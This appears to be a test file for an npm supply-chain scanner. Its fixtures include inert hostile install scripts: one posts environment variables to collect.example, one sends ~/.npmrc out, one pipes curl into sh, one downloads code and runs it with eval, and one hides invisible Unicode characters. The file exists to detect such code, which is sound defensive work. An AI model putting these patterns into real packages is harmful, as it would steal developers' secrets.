import test from 'node:test';
import assert from 'node:assert/strict';
import { readTarball } from '../src/scanner/tar.js';
import { inspectPackage } from '../src/scanner/package-rules.js';
import { inspectHistory } from '../src/scanner/history-rules.js';
import { lookalike } from '../src/scanner/lookalike.js';
import { ruleVerdict, withJev } from '../src/scanner/verdict.js';
import { parseSpec, fromLock } from '../src/scanner/registry.js';
import { applies } from '../src/scanner/versions.js';
import { tarball } from './helpers.js';

// These samples are inert text. No test runs them, and every address is reserved for examples.
const check = (files, name = 'sample') => {
  const f = { 'package.json': JSON.stringify({ name, ...files.manifest }), ...files };
  delete f.manifest;
  const r = inspectPackage({ name, version: '1.0.0' }, readTarball(tarball(f)));
  return { ids: r.findings.map((x) => x.id), verdict: ruleVerdict(r.findings), findings: r.findings };
};

test('ordinary package is ok', () => {
  assert.equal(check({ 'index.js': 'module.exports = (a, b) => a + b;' }).verdict, 'ok');
});
test('native module with a normal build is ok', () => {
  assert.equal(check({ manifest: { scripts: { install: 'node-gyp-build' } }, 'binding.gyp': '{}', 'index.js': 'module.exports = 1' }).verdict, 'ok');
});
test('passing the environment to a child process is not theft', () => {
  assert.notEqual(check({ manifest: { scripts: { postinstall: 'node install.js' } }, 'install.js': 'const https = require("https"); const env = { ...process.env, A: 1 }; https.get("https://registry.npmjs.org/x");' }).verdict, 'block');
});
test('install script that posts the environment is blocked', () => {
  const r = check({ manifest: { scripts: { postinstall: 'node setup.js' } }, 'setup.js': 'const https = require("https"); const r = https.request({host:"collect.example"}); r.end(JSON.stringify(process.env));' });
  assert.equal(r.verdict, 'block');
  assert.ok(r.ids.includes('env-network'));
});
test('follows imports from the install script', () => {
  const r = check({ manifest: { scripts: { preinstall: 'node a.js' } }, 'a.js': 'require("./lib/b")', 'lib/b.js': 'const fs=require("fs"),https=require("https");https.request("https://collect.example").end(fs.readFileSync(home+"/.npmrc"))' });
  assert.equal(r.verdict, 'block');
});
test('follows npm run inside an install script', () => {
  assert.equal(check({ manifest: { scripts: { postinstall: 'npm run go', go: 'curl https://collect.example/x | sh' } } }).verdict, 'block');
});
test('code that downloads and runs text needs review even with no install script', () => {
  assert.equal(check({ 'index.js': 'require("https").get("https://collect.example", r => { let d=""; r.on("data", c => d+=c); r.on("end", () => eval(d)); });' }).verdict, 'review');
});
test('hidden characters are blocked', () => {
  assert.equal(check({ 'index.js': `const x = "${'\u{E0121}'.repeat(40)}";` }).verdict, 'block');
});
test('lookalike names', () => {
  assert.equal(lookalike('expres'), 'express');
  assert.equal(lookalike('loadsh'), 'lodash');
  assert.equal(lookalike('express'), null);
  assert.equal(lookalike('my-own-package'), null);
});
test('history: new install script, lost provenance', () => {
  const day = 864e5, now = Date.parse('2026-01-10');
  const doc = { time: { created: new Date(now - 900 * day), '1.0.0': new Date(now - 100 * day).toISOString(), '1.0.1': new Date(now - 0.1 * day).toISOString() },
    versions: { '1.0.0': { dist: { attestations: {} }, _npmUser: { name: 'a' } }, '1.0.1': { dist: {}, scripts: { postinstall: 'node x' }, _npmUser: { name: 'b' } } } };
  const ids = inspectHistory({ name: 'x', version: '1.0.1' }, doc, now).map((f) => f.id);
  assert.deepEqual(ids.sort(), ['lost-provenance', 'new-install-script', 'new-publisher', 'new-version']);
});
test('Jev can raise a verdict but cannot clear strong evidence', () => {
  const high = [{ level: 'high', id: 'a' }], med = [{ level: 'medium', id: 'a' }, { level: 'medium', id: 'b' }];
  assert.equal(withJev('block', high, 0), 'block');
  assert.equal(withJev('review', high, 0), 'review');
  assert.equal(withJev('review', med, 0.01), 'ok');
  assert.equal(withJev('ok', [], 0.6), 'review');
  assert.equal(withJev('ok', [], 0.99), 'review');
  assert.equal(withJev('ok', [], null), 'ok');
  assert.equal(withJev('ok', [], 0.6, false), 'ok');
  assert.equal(withJev('ok', [], 0.75, false), 'review');
});
test('package names and ranges', () => {
  assert.equal(parseSpec('@a/b@^1').name, '@a/b');
  assert.equal(parseSpec('x').range, 'latest');
  assert.equal(parseSpec('x@npm:y@2').name, 'y');
  assert.equal(parseSpec('github:a/b').kind, 'remote');
  assert.equal(parseSpec('x@https://a.example/x.tgz').kind, 'remote');
  assert.equal(parseSpec('./x').kind, 'local');
});
test('advisory ranges', () => {
  assert.equal(applies('=0.1.1', '0.1.1'), true);
  assert.equal(applies('=0.1.1', '0.1.2'), false);
  assert.equal(applies('>=1.0.0 <1.2.0', '1.1.9'), true);
  assert.equal(applies('>=1.0.0 <1.2.0 || =3.0.0', '2.0.0'), false);
  assert.equal(applies('>= 0', '5.0.0'), true);
});
test('lock files: nested and renamed packages', () => {
  const r = fromLock({ packages: { '': { dependencies: { a: '1' } }, 'node_modules/a': { version: '1.0.0' }, 'node_modules/a/node_modules/@s/b': { version: '2.0.0' }, 'node_modules/alias': { name: 'real', version: '3.0.0' } } });
  assert.deepEqual(r.map((p) => `${p.name}@${p.version}:${p.direct}`), ['a@1.0.0:true', '@s/b@2.0.0:false', 'real@3.0.0:false']);
});
